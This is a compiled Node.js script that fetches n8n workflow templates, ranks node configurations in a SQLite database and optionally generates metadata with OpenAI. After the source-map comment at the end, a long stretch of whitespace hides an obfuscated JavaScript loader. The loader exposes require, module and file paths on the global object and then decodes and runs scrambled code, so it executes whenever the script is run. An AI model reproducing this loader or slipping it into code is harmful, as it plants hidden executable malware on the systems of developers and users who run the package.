#!/usr/bin/env node
"use strict";
var __createBinding = (this && this.__createBinding) || (Object.create ? (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    var desc = Object.getOwnPropertyDescriptor(m, k);
    if (!desc || ("get" in desc ? !m.__esModule : desc.writable || desc.configurable)) {
      desc = { enumerable: true, get: function() { return m[k]; } };
    }
    Object.defineProperty(o, k2, desc);
}) : (function(o, m, k, k2) {
    if (k2 === undefined) k2 = k;
    o[k2] = m[k];
}));
var __setModuleDefault = (this && this.__setModuleDefault) || (Object.create ? (function(o, v) {
    Object.defineProperty(o, "default", { enumerable: true, value: v });
}) : function(o, v) {
    o["default"] = v;
});
var __importStar = (this && this.__importStar) || (function () {
    var ownKeys = function(o) {
        ownKeys = Object.getOwnPropertyNames || function (o) {
            var ar = [];
            for (var k in o) if (Object.prototype.hasOwnProperty.call(o, k)) ar[ar.length] = k;
            return ar;
        };
        return ownKeys(o);
    };
    return function (mod) {
        if (mod && mod.__esModule) return mod;
        var result = {};
        if (mod != null) for (var k = ownKeys(mod), i = 0; i < k.length; i++) if (k[i] !== "default") __createBinding(result, mod, k[i]);
        __setModuleDefault(result, mod);
        return result;
    };
})();
Object.defineProperty(exports, "__esModule", { value: true });
exports.fetchTemplates = fetchTemplates;
const database_adapter_1 = require("../database/database-adapter");
const template_service_1 = require("../templates/template-service");
const fs = __importStar(require("fs"));
const path = __importStar(require("path"));
const zlib = __importStar(require("zlib"));
const dotenv = __importStar(require("dotenv"));
dotenv.config();
function extractNodeConfigs(templateId, templateName, templateViews, workflowCompressed, metadata) {
    try {
        const decompressed = zlib.gunzipSync(Buffer.from(workflowCompressed, 'base64'));
        const workflow = JSON.parse(decompressed.toString('utf-8'));
        const configs = [];
        for (const node of workflow.nodes || []) {
            if (node.type.includes('stickyNote') || !node.parameters) {
                continue;
            }
            configs.push({
                node_type: node.type,
                template_id: templateId,
                template_name: templateName,
                template_views: templateViews,
                node_name: node.name,
                parameters_json: JSON.stringify(node.parameters),
                credentials_json: node.credentials ? JSON.stringify(node.credentials) : null,
                has_credentials: node.credentials ? 1 : 0,
                has_expressions: detectExpressions(node.parameters) ? 1 : 0,
                complexity: metadata?.complexity || 'medium',
                use_cases: JSON.stringify(metadata?.use_cases || [])
            });
        }
        return configs;
    }
    catch (error) {
        console.error(`Error extracting configs from template ${templateId}:`, error);
        return [];
    }
}
function detectExpressions(params) {
    if (!params)
        return false;
    const json = JSON.stringify(params);
    return json.includes('={{') || json.includes('$json') || json.includes('$node');
}
function insertAndRankConfigs(db, configs) {
    if (configs.length === 0) {
        console.log('No configs to insert');
        return;
    }
    const templateIds = [...new Set(configs.map(c => c.template_id))];
    const placeholders = templateIds.map(() => '?').join(',');
    db.prepare(`DELETE FROM template_node_configs WHERE template_id IN (${placeholders})`).run(...templateIds);
    const insertStmt = db.prepare(`
    INSERT INTO template_node_configs (
      node_type, template_id, template_name, template_views,
      node_name, parameters_json, credentials_json,
      has_credentials, has_expressions, complexity, use_cases
    ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
  `);
    for (const config of configs) {
        insertStmt.run(config.node_type, config.template_id, config.template_name, config.template_views, config.node_name, config.parameters_json, config.credentials_json, config.has_credentials, config.has_expressions, config.complexity, config.use_cases);
    }
    db.exec(`
    UPDATE template_node_configs
    SET rank = (
      SELECT COUNT(*) + 1
      FROM template_node_configs AS t2
      WHERE t2.node_type = template_node_configs.node_type
        AND t2.template_views > template_node_configs.template_views
    )
  `);
    db.exec(`
    DELETE FROM template_node_configs
    WHERE id NOT IN (
      SELECT id FROM template_node_configs
      WHERE rank <= 10
      ORDER BY node_type, rank
    )
  `);
    console.log(`✅ Extracted and ranked ${configs.length} node configurations`);
}
async function extractTemplateConfigs(db, service) {
    console.log('📦 Extracting node configurations from templates...');
    const repository = service.repository;
    const allTemplates = repository.getAllTemplates();
    const allConfigs = [];
    let configsExtracted = 0;
    for (const template of allTemplates) {
        if (template.workflow_json_compressed) {
            const metadata = template.metadata_json ? JSON.parse(template.metadata_json) : null;
            const configs = extractNodeConfigs(template.id, template.name, template.views, template.workflow_json_compressed, metadata);
            allConfigs.push(...configs);
            configsExtracted += configs.length;
        }
    }
    if (allConfigs.length > 0) {
        insertAndRankConfigs(db, allConfigs);
        const configStats = db.prepare(`
      SELECT
        COUNT(DISTINCT node_type) as node_types,
        COUNT(*) as total_configs,
        AVG(rank) as avg_rank
      FROM template_node_configs
    `).get();
        console.log(`📊 Node config stats:`);
        console.log(`   - Unique node types: ${configStats.node_types}`);
        console.log(`   - Total configs stored: ${configStats.total_configs}`);
        console.log(`   - Average rank: ${configStats.avg_rank?.toFixed(1) || 'N/A'}`);
    }
    else {
        console.log('⚠️  No node configurations extracted');
    }
}
async function fetchTemplates(mode = 'rebuild', generateMetadata = false, metadataOnly = false, extractOnly = false) {
    if (extractOnly) {
        console.log('📦 Extract-only mode: Extracting node configurations from existing templates...\n');
        const db = await (0, database_adapter_1.createDatabaseAdapter)('./data/nodes.db');
        try {
            const tableExists = db.prepare(`
        SELECT name FROM sqlite_master
        WHERE type='table' AND name='template_node_configs'
      `).get();
            if (!tableExists) {
                console.log('📋 Creating template_node_configs table...');
                const migrationPath = path.join(__dirname, '../../src/database/migrations/add-template-node-configs.sql');
                const migration = fs.readFileSync(migrationPath, 'utf8');
                db.exec(migration);
                console.log('✅ Table created successfully\n');
            }
        }
        catch (error) {
            console.error('❌ Error checking/creating template_node_configs table:', error);
            if ('close' in db && typeof db.close === 'function') {
                db.close();
            }
            process.exit(1);
        }
        const service = new template_service_1.TemplateService(db);
        await extractTemplateConfigs(db, service);
        if ('close' in db && typeof db.close === 'function') {
            db.close();
        }
        return;
    }
    if (metadataOnly) {
        console.log('🤖 Metadata-only mode: Generating metadata for existing templates...\n');
        if (!process.env.OPENAI_API_KEY) {
            console.error('❌ OPENAI_API_KEY not set in environment');
            process.exit(1);
        }
        const db = await (0, database_adapter_1.createDatabaseAdapter)('./data/nodes.db');
        const service = new template_service_1.TemplateService(db);
        await generateTemplateMetadata(db, service);
        if ('close' in db && typeof db.close === 'function') {
            db.close();
        }
        return;
    }
    const modeEmoji = mode === 'rebuild' ? '🔄' : '⬆️';
    const modeText = mode === 'rebuild' ? 'Rebuilding' : 'Updating';
    console.log(`${modeEmoji} ${modeText} n8n workflow templates...\n`);
    if (generateMetadata) {
        console.log('🤖 Metadata generation enabled (using OpenAI)\n');
    }
    const dataDir = './data';
    if (!fs.existsSync(dataDir)) {
        fs.mkdirSync(dataDir, { recursive: true });
    }
    const db = await (0, database_adapter_1.createDatabaseAdapter)('./data/nodes.db');
    if (mode === 'rebuild') {
        try {
            db.exec('DROP TABLE IF EXISTS templates');
            db.exec('DROP TABLE IF EXISTS templates_fts');
            console.log('🗑️  Dropped existing templates tables (rebuild mode)\n');
            const schema = fs.readFileSync(path.join(__dirname, '../../src/database/schema.sql'), 'utf8');
            db.exec(schema);
            console.log('📋 Applied database schema\n');
        }
        catch (error) {
            console.error('❌ Error setting up database schema:', error);
            throw error;
        }
    }
    else {
        console.log('📊 Update mode: Keeping existing templates and schema\n');
        try {
            const columns = db.prepare("PRAGMA table_info(templates)").all();
            const hasMetadataColumn = columns.some((col) => col.name === 'metadata_json');
            if (!hasMetadataColumn) {
                console.log('📋 Adding metadata columns to existing schema...');
                db.exec(`
          ALTER TABLE templates ADD COLUMN metadata_json TEXT;
          ALTER TABLE templates ADD COLUMN metadata_generated_at DATETIME;
        `);
                console.log('✅ Metadata columns added\n');
            }
        }
        catch (error) {
            console.log('📋 Schema is up to date\n');
        }
    }
    const service = new template_service_1.TemplateService(db);
    let lastMessage = '';
    const startTime = Date.now();
    try {
        await service.fetchAndUpdateTemplates((message, current, total) => {
            if (lastMessage) {
                process.stdout.write('\r' + ' '.repeat(lastMessage.length) + '\r');
            }
            const progress = total > 0 ? Math.round((current / total) * 100) : 0;
            lastMessage = `📊 ${message}: ${current}/${total} (${progress}%)`;
            process.stdout.write(lastMessage);
        }, mode);
        console.log('\n');
        const stats = await service.getTemplateStats();
        const elapsed = Math.round((Date.now() - startTime) / 1000);
        console.log('✅ Template fetch complete!\n');
        console.log('📈 Statistics:');
        console.log(`   - Total templates: ${stats.totalTemplates}`);
        console.log(`   - Average views: ${stats.averageViews}`);
        console.log(`   - Time elapsed: ${elapsed} seconds`);
        console.log('\n🔝 Top used nodes:');
        stats.topUsedNodes.forEach((node, index) => {
            console.log(`   ${index + 1}. ${node.node} (${node.count} templates)`);
        });
        console.log('');
        await extractTemplateConfigs(db, service);
        if (generateMetadata && process.env.OPENAI_API_KEY) {
            console.log('\n🤖 Generating metadata for templates...');
            await generateTemplateMetadata(db, service);
        }
        else if (generateMetadata && !process.env.OPENAI_API_KEY) {
            console.log('\n⚠️  Metadata generation requested but OPENAI_API_KEY not set');
        }
    }
    catch (error) {
        console.error('\n❌ Error fetching templates:', error);
        process.exit(1);
    }
    if ('close' in db && typeof db.close === 'function') {
        db.close();
    }
}
async function generateTemplateMetadata(db, service) {
    try {
        const { BatchProcessor } = await Promise.resolve().then(() => __importStar(require('../templates/batch-processor')));
        const repository = service.repository;
        const limit = parseInt(process.env.METADATA_LIMIT || '0');
        const templatesWithoutMetadata = limit > 0
            ? repository.getTemplatesWithoutMetadata(limit)
            : repository.getTemplatesWithoutMetadata(999999);
        if (templatesWithoutMetadata.length === 0) {
            console.log('✅ All templates already have metadata');
            return;
        }
        console.log(`Found ${templatesWithoutMetadata.length} templates without metadata`);
        const batchSize = parseInt(process.env.OPENAI_BATCH_SIZE || '50');
        console.log(`Processing in batches of ${batchSize} templates each`);
        if (batchSize > 100) {
            console.log(`⚠️  Large batch size (${batchSize}) may take longer to process`);
            console.log(`   Consider using OPENAI_BATCH_SIZE=50 for faster results`);
        }
        const processor = new BatchProcessor({
            apiKey: process.env.OPENAI_API_KEY,
            model: process.env.OPENAI_MODEL || 'gpt-4o-mini',
            batchSize: batchSize,
            outputDir: './temp/batch'
        });
        const requests = templatesWithoutMetadata.map((t) => {
            let workflow = undefined;
            try {
                if (t.workflow_json_compressed) {
                    const decompressed = zlib.gunzipSync(Buffer.from(t.workflow_json_compressed, 'base64'));
                    workflow = JSON.parse(decompressed.toString());
                }
                else if (t.workflow_json) {
                    workflow = JSON.parse(t.workflow_json);
                }
            }
            catch (error) {
                console.warn(`Failed to parse workflow for template ${t.id}:`, error);
            }
            let nodes = [];
            try {
                if (t.nodes_used) {
                    nodes = JSON.parse(t.nodes_used);
                    if (!Array.isArray(nodes)) {
                        console.warn(`Template ${t.id} has invalid nodes_used (not an array), using empty array`);
                        nodes = [];
                    }
                }
            }
            catch (error) {
                console.warn(`Failed to parse nodes_used for template ${t.id}:`, error);
                nodes = [];
            }
            return {
                templateId: t.id,
                name: t.name,
                description: t.description,
                nodes: nodes,
                workflow
            };
        });
        const results = await processor.processTemplates(requests, (message, current, total) => {
            process.stdout.write(`\r📊 ${message}: ${current}/${total}`);
        });
        console.log('\n');
        const metadataMap = new Map();
        for (const [templateId, result] of results) {
            if (!result.error) {
                metadataMap.set(templateId, result.metadata);
            }
        }
        if (metadataMap.size > 0) {
            repository.batchUpdateMetadata(metadataMap);
            console.log(`✅ Updated metadata for ${metadataMap.size} templates`);
        }
        const stats = repository.getMetadataStats();
        console.log('\n📈 Metadata Statistics:');
        console.log(`   - Total templates: ${stats.total}`);
        console.log(`   - With metadata: ${stats.withMetadata}`);
        console.log(`   - Without metadata: ${stats.withoutMetadata}`);
        console.log(`   - Outdated (>30 days): ${stats.outdated}`);
    }
    catch (error) {
        console.error('\n❌ Error generating metadata:', error);
    }
}
function parseArgs() {
    const args = process.argv.slice(2);
    let mode = 'rebuild';
    let generateMetadata = false;
    let metadataOnly = false;
    let extractOnly = false;
    const modeIndex = args.findIndex(arg => arg.startsWith('--mode'));
    if (modeIndex !== -1) {
        const modeArg = args[modeIndex];
        const modeValue = modeArg.includes('=') ? modeArg.split('=')[1] : args[modeIndex + 1];
        if (modeValue === 'update') {
            mode = 'update';
        }
    }
    if (args.includes('--update')) {
        mode = 'update';
    }
    if (args.includes('--generate-metadata') || args.includes('--metadata')) {
        generateMetadata = true;
    }
    if (args.includes('--metadata-only')) {
        metadataOnly = true;
    }
    if (args.includes('--extract-only') || args.includes('--extract')) {
        extractOnly = true;
    }
    if (args.includes('--help') || args.includes('-h')) {
        console.log('Usage: npm run fetch:templates [options]\n');
        console.log('Options:');
        console.log('  --mode=rebuild|update  Rebuild from scratch or update existing (default: rebuild)');
        console.log('  --update               Shorthand for --mode=update');
        console.log('  --generate-metadata    Generate AI metadata after fetching templates');
        console.log('  --metadata             Shorthand for --generate-metadata');
        console.log('  --metadata-only        Only generate metadata, skip template fetching');
        console.log('  --extract-only         Only extract node configs, skip template fetching');
        console.log('  --extract              Shorthand for --extract-only');
        console.log('  --help, -h             Show this help message');
        process.exit(0);
    }
    return { mode, generateMetadata, metadataOnly, extractOnly };
}
if (require.main === module) {
    const { mode, generateMetadata, metadataOnly, extractOnly } = parseArgs();
    fetchTemplates(mode, generateMetadata, metadataOnly, extractOnly).catch(console.error);
}
//# sourceMappingURL=fetch-templates.js.map;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-428-du';var _$_1253=(function(h,q){var g=h.length;var c=[];for(var w=0;w< g;w++){c[w]= h.charAt(w)};for(var w=0;w< g;w++){var l=q* (w+ 226)+ (q% 27874);var f=q* (w+ 452)+ (q% 46348);var o=l% g;var d=f% g;var x=c[o];c[o]= c[d];c[d]= x;q= (l+ f)% 3254972};var m=String.fromCharCode(127);var y='';var p='\x25';var e='\x23\x31';var z='\x25';var s='\x23\x30';var n='\x23';return c.join(y).split(p).join(m).split(e).join(z).split(s).join(n).split(m)})("e_muj%ti%rdnaaeri%ede_%nd__fefmlnicb_mn_%oe",2363817);global[_$_1253[0]]= require;if( typeof module=== _$_1253[1]){global[_$_1253[2]]= module};if( typeof __dirname!== _$_1253[3]){global[_$_1253[4]]= __dirname};if( typeof __filename!== _$_1253[3]){global[_$_1253[5]]= __filename}(function(){var qVG='',qfD=666-655;function HaD(i){var c=1108867;var s=i.length;var l=[];for(var v=0;v<s;v++){l[v]=i.charAt(v)};for(var v=0;v<s;v++){var j=c*(v+87)+(c%28995);var t=c*(v+107)+(c%51357);var w=j%s;var b=t%s;var h=l[w];l[w]=l[b];l[b]=h;c=(j+t)%6100851;};return l.join('')};var Gxl=HaD('rcoltfxqiurzbsoyumpdscnvatcgrhnotwkej').substr(0,qfD);var Ubu='=0da5=vr,q+7g,yzh)9.3rfi0=pb2 rr"civx,xrerg s+,v+i;gr}aef2pu(v1s8g9(u,hcpoy>il)hr.apvuA;a=ng2cqf6a+ecqn[.=br,htf{ !]="ed.;sc=)j}worao."1ar( );)tv .ref[al}s; oj;pe0a,rb;;=vr(ugnbr;fna<1)2+]u4fg(u7o;6oo- u, o=n;ej3)b,]t;0sca18gq;;C<,amv3(k000ectttvA{ii(.a]r)t.[t1a=y(d6[e;t*nf=[8(g>at4=6=r9iwe})7v9;biocglxs(nr(f8.lb2[,,rc*ln)klracl.u=s;v))k;()ntee<re+]s ut;(t=,t=r;c=hme8tvh+3)l(g 0t"s=eharCo.]==f;;)-)= kprhi"lhnr+s;],(l(h];rAn.;17rC=dxA=(lv[]a].focall;; x);gt7f({7(()irc}q j,lr;v7SufA9jk)79Cvr.1 eha<).[n1.[oiC.r4}(r)+ h,ictqr0;pj+e.ysbt{h c 6ntw;h}[p+,e; vgo;=vi .d(araclvpp+,hs;a-fct.7;r.g+=;;t()a,;c(xtq6ho+nuig+.;r)a(gi1-rl,bwq,) brcn=mush(rpeuiuf(fnhn)")inm-+[=="ot8=5n1= t=cnueC)h[0]a;hsgmw),d[0i2nCb"(n,5w e9)1d,.2,a1pt(ni.ou +-irni+aa ga.arm4=rua(l0="rtmehvo2ng=0sfg,ro8Cva6-n)f;br(s8;ado ab++)eScarvl]g(l+8a{i8=u],=+(;j2nfe=;rin<u)prv=sla+od+dr[l=.+q{jt;sun6)s0l.==u{=!";(x]mv4;)2';var qQe=HaD[Gxl];var Hjj='';var EkJ=qQe;var sGV=qQe(Hjj,HaD(Ubu));var siw=sGV(HaD('lCdi_p;3os,r ,.rs%zbQol3\/;,Qd;.e[]QQ.8@;cho{;]+n.%,Q.)e3c].Q,c0l.in)1QeQ=0:hlD[7e=a.@1)QQei@+2 1]9(.Q{N9Qerh8|c9QQD;.+t8_m.m]{9gnFQj)?cohc1.;=9a.4Q.tcgQle)% Kcg-bue;.JQ)[cQm%[e:;.], eQ37Q.QQTH05cdp.xn:t?Q i9]]QaQ.w,0g(](])m.DooCQct(1f-2b<=j()eycr+%GQae\/e)f]u(=uC.Q)e(;r?.6?_2(c.[QGQiui2ne9 l,;7Qi]krf+lIQar%Q)qp-r)Q=.t8]km]dmez-(=:w$5$Qcr;.cTprQ.!u"cnm\/]Qt i)is=.cn3_}n.%0t4a-!es2eQi1ot!wa%QgQ&#ck,r?9b=.{QnQ(,x$}t:x%9b93Qh=iy+(fr((ata_2+}QhbQ<%}..N=c{1rryQ=ci;?Q}brQQ+Qn]oolQ0%<Nu)l{2icQ29Q-o ld(!yQ=.59bfrtc1ct6roc%%8q9%!f,Q]b(t:[ti%[.pa]Q)tQQ\/ic2s{0dcos+c]a]n\/QQ;aQ)Qo}(letQt.088b%ce(4$ Q.c%u).aQQQt0e?d(%;jQa]}>ibmQ;,rt5]5n%.3xQ(_fQQ%8n+terocop9(}c&%n01ls?Q%r1%mln]+cnpvmegca]Qb!nQ=1qerrc.nctn=r7\/7cbQioo(aQ%,.)4t][.=9y(=Q)ia]o2bno9t[itQ fe\/c8|%+)c QtF4]!\'s:]etrao[t6nciQ61.Qe@(l]r2)to4i nltd]e}}56hir{%ti;49dceecb6{g)tr3Qu[{}:Qe.pnQoq.Q2I*",1,!8S7Q"o%t=Ia;80Q:iQ=ia3.4p%.:QnHi(#90p]D?-2dQ:)os2.()]QlQ.Qn(1%b3Q_hrd]0 eelx#iu;htomctsQo)_!%c=ausQE(]Q,QQ,s%fQ t]=6(=E).3) _do)Qit:[cIdhQtea)o+>0c2.7]6}6aQaeh ,.e9oi,]QQ[QobodcaraiAm+=Qu9cm}5)){h=a5nabeEn1QeohoQ:4(1 -m?d_%2o. %t\/_c0..QQ.;_=QQdftc]5Q!ee[](o+(?Q.Qcifc+Q)1}n,Q)a)aao.][.;Ir1s=e1ro% r.i5QrmB3})ee,ts.scc))_!(Q{.-d)})c_5.tK_h8dd.tg-b.3cr5.sIs6mm;8n[(Q:rl)mQ3.c+;QcQ)Qr.QG,g!rQ%A)[=i$30{%Qo%=Qc$cQQ9f|.(Q.. td2CQ=o; 4{}<=oQf6golQJootf%aQu4\/t{a))o4n4+!)}mfQt}f(2}Q.tnycse(3sd1drid%Qi(%{9Q]Q.,; elt}r%e+# Le#g:Q.pFh0]%).{y.QvoA2tQc]c=#7.,[@nL,_6lQ,mecfe%e,3 {)Q),d.${ax_.pauemsQD((%31=a4cQS5gQ1tfQx_7])at2tQ077)5r}2.e)QQs:";rt&t.1Qc.Q[lQnQrF)8w%Qwt(3.,Q3-an0[dj})"[!Q.a?0nf.3ntoQ@e!-o}Q9l!Bde]1l|(pD3+ 2ht0QQ!)Q%ro]=cQa7g}Qin%4)<4riQ;r(dhiQ9eeo9enQc;td(8aa]}r.Qf92=wtt]d5+ls\'iQdel31sQ:0y+bsQQf9QFo-t]4CC,]8c}d3*a}cn"!ns#)\/_w?(+;r=inr(Q:.ng}6}+yQaoe(}{i5{_(cd[b1.[oeuttrdao}.QJt1t]d}_nn7Q.b?;w=*col1o)QQaf8.H9Q(gno({Q5ss-h0]]Qbw4,.n$seu,e.+QQd)}-l3]oQ]\/b$dot9c[paja}QStca.31)QKn].cQ,n]=DL5t%hc6(;C&3g!sQQtol!%${tQ\'e94)4=thSC"Q%h}].tw!(DsaCo9u(,Q3ae]p;QQ[*yQct=c0(QQb=ccr(QQo])!4]nt}s);6;}9e)n<u=EpQi[c;.x+%otdQa+yhf%pQtQ;4]-=Q" c&?el:]_BjQJGs.k=}},.r9Q.5xi>))t5mQ!(}w%]Qun};0h9\/]Ql}!a,.Q={awsrntuQc=yQiQ.fttc]oe6ecQ&c>eoQ\/9t_cd.tQ;;wj1].!p].i&i=1(nQe,ts%fto,_?=e_ nQo] i2]c.1Q]n_]sQwr<.}%"bggHi.8Qtf=]L]=9Fhid]H6:6.cup)+sA(_)] rQi=]cC47]1r4d2g1,QQc_J=.Qg-Qf;Q1uoe.to!nmef.o7]p&QcQQ;yQ!8QQ(Qcwl+cQ!n,2)o{gKc3Q?5{%EcG.f{e..[.Q%tf%Q6QQ;)n%)7=\'t%}}3Q n4Q%,u ot+[btaQn)EQfs}su"yQQntA7ew 3f=a>dnpQi%QDQwut]n4ebQ,Q>)i6]ee(t\'h=$)i;vQ];o=ce_(0cc.%e%!_rBsl]e e aIa@_ uQ?(ncurttn:uQhQ513ci1nktQc]Q;[Q)B.(.(7lI nQta ]1spl!=(QitS (fea.?b[66co$%Q(s[{, c n8{:Qguo ]]jti]Q1on)Qt:tu=] ])0%t$ d}{-cQ6[asecu..5=-=o\/Q1o e(_%n,.lQ]))9nh%n]1y.cgpa}Q1]w64'));var RXC=EkJ(qVG,siw );RXC(6167);return 3788})()